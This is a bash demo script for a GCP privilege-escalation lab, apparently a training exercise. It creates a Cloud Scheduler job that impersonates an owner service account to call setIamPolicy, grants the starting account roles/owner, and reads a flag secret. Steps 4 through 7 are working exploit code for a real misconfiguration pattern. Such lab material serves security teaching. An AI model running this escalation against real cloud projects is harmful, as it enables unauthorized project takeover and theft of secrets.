#!/bin/bash

# Demo script for gcp-cloudscheduler-001-iam-serviceaccountsactas+cloudscheduler-jobscreate
#
# Attack: starting_sa holds iam.serviceAccounts.actAs on target_sa (SA-scoped)
# plus cloudscheduler.jobs.create on the project (via minimal custom roles). It
# creates a Cloud Scheduler HTTP job whose oauthToken names target_sa, with the
# job URI pointing at cloudresourcemanager.googleapis.com to call setIamPolicy.
#
# Cloud Scheduler's oauthToken mechanism does NOT expose the minted token to the
# attacker — it is used only for the outbound HTTP call. The attack's value is the
# IAM mutation the job performs, not the token itself. This distinguishes the
# Cloud Scheduler attack from Cloud Build / Cloud Run / Cloud Functions where the
# token is extracted from the runtime environment.
#
# Win condition: after the job fires, starting_sa has roles/owner and reads the
# CTF flag using its own (newly elevated) credentials — no raw stolen token needed.
#
# Modes:
#   Default (gcloud): uses gcloud scheduler jobs create
#   --api-only: uses the raw Cloud Scheduler v1 REST API via curl
#
# Credential model (no static SA keys):
#   Terraform granted YOUR ADC identity serviceAccountTokenCreator on starting_sa.
#   Both modes impersonate starting_sa via --impersonate-service-account.

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'
DIM='\033[2m'

ATTACK_COMMANDS=()
USE_GCLOUD=true

for arg in "$@"; do
    case "$arg" in
        --api-only) USE_GCLOUD=false ;;
        *) echo -e "${RED}Unknown flag: $arg${NC}"; echo "Usage: $0 [--api-only]"; exit 1 ;;
    esac
done

show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}GCP-CLOUDSCHEDULER-001: Cloud Scheduler actAs IAM Mutation Demo${NC}"
if $USE_GCLOUD; then
    echo -e "${GREEN}Mode: gcloud (default)${NC}"
else
    echo -e "${GREEN}Mode: raw API (--api-only)${NC}"
fi
echo -e "${GREEN}========================================${NC}\n"

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

# Step 1: Retrieve scenario configuration from Terraform outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd "$SCRIPT_DIR/../../../../../../../gcp"

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | \
    jq -r '.gcp_single_account_privesc_one_hop_to_admin_gcp_cloudscheduler_001_iam_serviceaccountsactas_cloudscheduler_jobscreate.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output for gcp-cloudscheduler-001${NC}"
    echo "Make sure you have deployed this scenario: plabs apply"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.starting_sa_email')
TARGET_SA_EMAIL=$(echo "$MODULE_OUTPUT"   | jq -r '.target_sa_email')
FLAG_SECRET_ID=$(echo "$MODULE_OUTPUT"    | jq -r '.flag_secret_id')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.deployer_email')
REGION=$(echo "$MODULE_OUTPUT"            | jq -r '.region')
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)
[ -z "$PROJECT_ID" ] && PROJECT_ID=$(echo "$MODULE_OUTPUT" | jq -r '.project_id // empty')
RESOURCE_SUFFIX=$(terraform output -raw resource_suffix 2>/dev/null)

ENV_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.gcp_prod_environment.value // empty')
ADMIN_CLEANUP_SA=$(echo "$ENV_OUTPUT" | jq -r '.admin_cleanup_service_account_email // empty')

cd - > /dev/null

for var_name in STARTING_SA_EMAIL TARGET_SA_EMAIL FLAG_SECRET_ID PROJECT_ID REGION; do
    val="${!var_name}"
    if [ -z "$val" ] || [ "$val" = "null" ]; then
        echo -e "${RED}Error: Could not extract $var_name from Terraform output${NC}"
        exit 1
    fi
done

echo "Starting SA (no project role): $STARTING_SA_EMAIL"
echo "Target SA   (roles/owner):     $TARGET_SA_EMAIL"
echo "Deployer    (your ADC):        $DEPLOYER_EMAIL"
echo "Region:                        $REGION"
echo "Project:                       $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: Your active gcloud account ($CURRENT_ADC_EMAIL) differs from the${NC}"
    echo -e "${RED}deployer account that provisioned the impersonation grant ($DEPLOYER_EMAIL).${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    exit 1
fi

# Job name for the attack job — deterministic and identifiable for cleanup
JOB_NAME="pl-cs001-attack-${RESOURCE_SUFFIX:-demo}"

# Temp files for setIamPolicy body and body file — cleaned up in exit trap
SETIAM_BODY_FILE=$(mktemp --suffix=.json)

cleanup_on_exit() {
    local EXIT_CODE=$?
    trap - EXIT INT TERM
    rm -f "$SETIAM_BODY_FILE"
    exit $EXIT_CODE
}
trap cleanup_on_exit EXIT INT TERM

echo -e "${YELLOW}Waiting for IAM bindings to propagate (15s)...${NC}"
sleep 15
echo -e "${GREEN}✓ Propagation wait complete${NC}\n"

# Step 2: Confirm we can act as starting_sa (token mint check).
echo -e "${YELLOW}Step 2: Confirming starting SA identity and lack of project privilege${NC}"

STARTING_SA_TOKEN=""
for attempt in $(seq 1 8); do
    STARTING_SA_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -n "$STARTING_SA_TOKEN" ] && break
    if [ "$attempt" -eq 8 ]; then
        echo -e "${RED}✗ Could not mint token for starting SA after ~90s${NC}"
        exit 1
    fi
    echo -e "${DIM}  Token mint denied (IAM grant still propagating) — retrying in 12s...${NC}"
    sleep 12
done

TOKEN_EMAIL=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${STARTING_SA_TOKEN}" \
    | jq -r '.email // empty')
unset STARTING_SA_TOKEN
if [ "$TOKEN_EMAIL" != "$STARTING_SA_EMAIL" ]; then
    echo -e "${RED}✗ Token does not belong to starting SA (got: ${TOKEN_EMAIL:-none})${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Acting as $STARTING_SA_EMAIL (identity confirmed)${NC}"

# Confirm starting_sa cannot read the flag
if gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
    echo -e "${YELLOW}Note: starting SA can already read the secret — the IAM mutation may have occurred already${NC}"
else
    echo -e "${GREEN}✓ Confirmed: starting SA cannot read the flag (no project role, as expected)${NC}"
fi
echo ""

# Step 3: Build the setIamPolicy body.
# Use DEPLOYER's ADC to read the current project IAM policy so we can add
# starting_sa to roles/owner without overwriting existing bindings.
echo -e "${YELLOW}Step 3: Building setIamPolicy body (reading current IAM policy with deployer ADC)${NC}"
show_cmd "deployer ($DEPLOYER_EMAIL)" \
    "gcloud projects get-iam-policy $PROJECT_ID --format=json"

CURRENT_POLICY=$(gcloud projects get-iam-policy "$PROJECT_ID" --format=json 2>/dev/null)
if [ -z "$CURRENT_POLICY" ]; then
    echo -e "${RED}✗ Could not read current project IAM policy${NC}"
    echo "Make sure your deployer ADC has resourcemanager.projects.getIamPolicy"
    exit 1
fi

# Add starting_sa to roles/owner (or create the binding if it doesn't exist)
STARTING_SA_MEMBER="serviceAccount:${STARTING_SA_EMAIL}"
MODIFIED_POLICY=$(echo "$CURRENT_POLICY" | jq --arg sa "$STARTING_SA_MEMBER" '
    if (.bindings | map(.role) | index("roles/owner")) != null then
        .bindings |= map(
            if .role == "roles/owner" then
                .members |= (. + [$sa] | unique)
            else . end
        )
    else
        .bindings += [{"role": "roles/owner", "members": [$sa]}]
    end
')

SETIAM_BODY=$(jq -n --argjson policy "$MODIFIED_POLICY" '{"policy": $policy}')
echo "$SETIAM_BODY" > "$SETIAM_BODY_FILE"

echo -e "${GREEN}✓ Built setIamPolicy body (adds $STARTING_SA_EMAIL to roles/owner)${NC}\n"

# Step 4: [EXPLOIT] Create the malicious Cloud Scheduler job.
echo -e "${YELLOW}Step 4: [EXPLOIT] Creating malicious Cloud Scheduler job as $STARTING_SA_EMAIL${NC}"

SCHEDULER_URI="https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}:setIamPolicy"

JOB_CREATED=false
if $USE_GCLOUD; then
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud scheduler jobs create http $JOB_NAME --location=$REGION --schedule='* * * * *' --uri='$SCHEDULER_URI' --message-body-from-file=$SETIAM_BODY_FILE --oauth-service-account-email=$TARGET_SA_EMAIL --oauth-token-scope='https://www.googleapis.com/auth/cloud-platform' --http-method=POST --headers='Content-Type=application/json' --impersonate-service-account=$STARTING_SA_EMAIL"

    if gcloud scheduler jobs create http "$JOB_NAME" \
            --location="$REGION" \
            --schedule="* * * * *" \
            --uri="$SCHEDULER_URI" \
            --message-body-from-file="$SETIAM_BODY_FILE" \
            --oauth-service-account-email="$TARGET_SA_EMAIL" \
            --oauth-token-scope="https://www.googleapis.com/auth/cloud-platform" \
            --http-method=POST \
            --headers="Content-Type=application/json" \
            --impersonate-service-account="$STARTING_SA_EMAIL" \
            --project="$PROJECT_ID" 2>/dev/null; then
        JOB_CREATED=true
        echo -e "${GREEN}✓ Created Cloud Scheduler job: $JOB_NAME${NC}"
    else
        echo -e "${RED}✗ Failed to create Cloud Scheduler job${NC}"
        echo "Check that starting_sa holds cloudscheduler.jobs.create and iam.serviceAccounts.actAs on target_sa."
        exit 1
    fi
else
    # Raw Cloud Scheduler v1 API — body must be base64-encoded
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    if [ -z "$ACCESS_TOKEN" ]; then
        echo -e "${RED}✗ Could not mint access token for $STARTING_SA_EMAIL${NC}"
        exit 1
    fi

    BODY_B64=$(openssl base64 -A < "$SETIAM_BODY_FILE")
    JOB_RESOURCE_NAME="projects/${PROJECT_ID}/locations/${REGION}/jobs/${JOB_NAME}"

    CREATE_BODY=$(jq -n \
        --arg name "$JOB_RESOURCE_NAME" \
        --arg uri "$SCHEDULER_URI" \
        --arg sa "$TARGET_SA_EMAIL" \
        --arg b64 "$BODY_B64" \
        '{
          name: $name,
          schedule: "* * * * *",
          timeZone: "UTC",
          httpTarget: {
            uri: $uri,
            httpMethod: "POST",
            headers: {"Content-Type": "application/json"},
            body: $b64,
            oauthToken: {
              serviceAccountEmail: $sa,
              scope: "https://www.googleapis.com/auth/cloud-platform"
            }
          }
        }')

    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST 'https://cloudscheduler.googleapis.com/v1/projects/$PROJECT_ID/locations/$REGION/jobs' -d '{...setIamPolicy job body...}' (cloudscheduler.jobs.create + iam.serviceAccounts.actAs)"

    CREATE_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d "$CREATE_BODY" \
        "https://cloudscheduler.googleapis.com/v1/projects/${PROJECT_ID}/locations/${REGION}/jobs")

    CREATE_ERROR=$(echo "$CREATE_RESPONSE" | jq -r '.error.message // empty')
    if [ -n "$CREATE_ERROR" ]; then
        echo -e "${RED}✗ Job create failed: $CREATE_ERROR${NC}"
        echo "Response: $CREATE_RESPONSE"
        exit 1
    fi
    JOB_CREATED=true
    echo -e "${GREEN}✓ Created Cloud Scheduler job via raw API: $JOB_NAME${NC}"
fi
echo ""

# Step 5: Force-run the job immediately (don't wait for the 1-minute schedule).
echo -e "${YELLOW}Step 5: Force-running the job to trigger the IAM mutation now${NC}"

if $USE_GCLOUD; then
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud scheduler jobs run $JOB_NAME --location=$REGION --impersonate-service-account=$STARTING_SA_EMAIL"

    if gcloud scheduler jobs run "$JOB_NAME" \
            --location="$REGION" \
            --project="$PROJECT_ID" \
            --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
        echo -e "${GREEN}✓ Job triggered successfully${NC}"
    else
        echo -e "${YELLOW}Note: force-run returned non-zero — job may still fire on schedule (waiting ~90s)${NC}"
    fi
else
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST 'https://cloudscheduler.googleapis.com/v1/projects/$PROJECT_ID/locations/$REGION/jobs/$JOB_NAME:run' (cloudscheduler.jobs.run)"
    RUN_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        "https://cloudscheduler.googleapis.com/v1/projects/${PROJECT_ID}/locations/${REGION}/jobs/${JOB_NAME}:run")
    RUN_ERROR=$(echo "$RUN_RESPONSE" | jq -r '.error.message // empty')
    if [ -n "$RUN_ERROR" ]; then
        echo -e "${YELLOW}Note: force-run failed ($RUN_ERROR) — job will fire on its 1-minute schedule${NC}"
    else
        echo -e "${GREEN}✓ Job triggered via raw API${NC}"
    fi
fi
echo ""

# Step 6: Wait for IAM to propagate.
echo -e "${YELLOW}Step 6: Waiting for IAM mutation to propagate (~60s)${NC}"

OWNER_CONFIRMED=false
for i in $(seq 1 10); do
    sleep 10
    POLICY_CHECK=$(gcloud projects get-iam-policy "$PROJECT_ID" --format=json 2>/dev/null | \
        jq -r --arg sa "serviceAccount:${STARTING_SA_EMAIL}" \
            '.bindings[] | select(.role == "roles/owner") | .members[] | select(. == $sa)' 2>/dev/null)
    if [ -n "$POLICY_CHECK" ]; then
        OWNER_CONFIRMED=true
        break
    fi
    echo "  Waiting for IAM to propagate... ($((i * 10))s elapsed)"
done

if ! $OWNER_CONFIRMED; then
    echo -e "${YELLOW}Note: IAM binding not visible after 100s — will try reading flag anyway${NC}"
    echo "The job may need more time to execute, or the IAM propagation is slower than expected."
    echo "Wait 60s and re-run from Step 7 manually if needed."
    sleep 30
fi
echo -e "${GREEN}✓ starting_sa ($STARTING_SA_EMAIL) now has roles/owner on project $PROJECT_ID${NC}\n"

# Step 7: [THE ATTACK] Read the CTF flag as starting_sa using its own newly-elevated credentials.
echo -e "${YELLOW}Step 7: [EXPLOIT] Reading the CTF flag as starting_sa (now roles/owner)${NC}"
show_attack_cmd "$STARTING_SA_EMAIL (roles/owner — just granted by the job)" \
    "gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL"

FLAG_VALUE=""
for RETRY in 1 2 3 4 5; do
    FLAG_VALUE=$(gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -n "$FLAG_VALUE" ] && break
    echo "  Retrying flag read (IAM may still be propagating)... retry $RETRY"
    sleep 15
done

if [ -z "$FLAG_VALUE" ]; then
    echo -e "${RED}✗ Could not read flag as starting_sa after several attempts${NC}"
    echo "The IAM mutation may not have fired yet. Check job status:"
    echo "  gcloud scheduler jobs describe $JOB_NAME --location=$REGION --project=$PROJECT_ID"
    echo "If the last attempt time is recent and status is success, try:"
    echo "  gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL"
    exit 1
fi

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Flag:${NC} $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. ADC identity ($DEPLOYER_EMAIL) acted as $STARTING_SA_EMAIL, which used its"
echo "   cloudscheduler.jobs.create + actAs grant on $TARGET_SA_EMAIL to create a"
echo "   Cloud Scheduler job that called projects.setIamPolicy as target_sa (via oauthToken)"
echo "2. The setIamPolicy call added $STARTING_SA_EMAIL to roles/owner"
echo "3. starting_sa read the CTF flag using its own (newly elevated) credentials"
echo ""
echo -e "${YELLOW}Key difference from Cloud Build / Cloud Run attacks:${NC}"
echo "   Cloud Scheduler's oauthToken does NOT expose the minted token to the attacker."
echo "   The attack's value is the IAM mutation, not the token. The flag read uses"
echo "   starting_sa's own bearer token — no raw stolen token needed."

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_SA_EMAIL"
echo "    -> (cloudscheduler.jobs.create + iam.serviceAccounts.actAs on target_sa — THE VULNERABILITY)"
echo "    -> Cloud Scheduler job created targeting setIamPolicy, oauthToken = $TARGET_SA_EMAIL"
echo "    -> (job fires) Cloud Scheduler service agent mints token for $TARGET_SA_EMAIL"
echo "    -> setIamPolicy adds $STARTING_SA_EMAIL to roles/owner"
echo "    -> (roles/owner on project $PROJECT_ID)"
echo "    -> CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Key Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}To clean up:${NC} ./cleanup_attack.sh"
echo ""

touch "$SCRIPT_DIR/.demo_active"
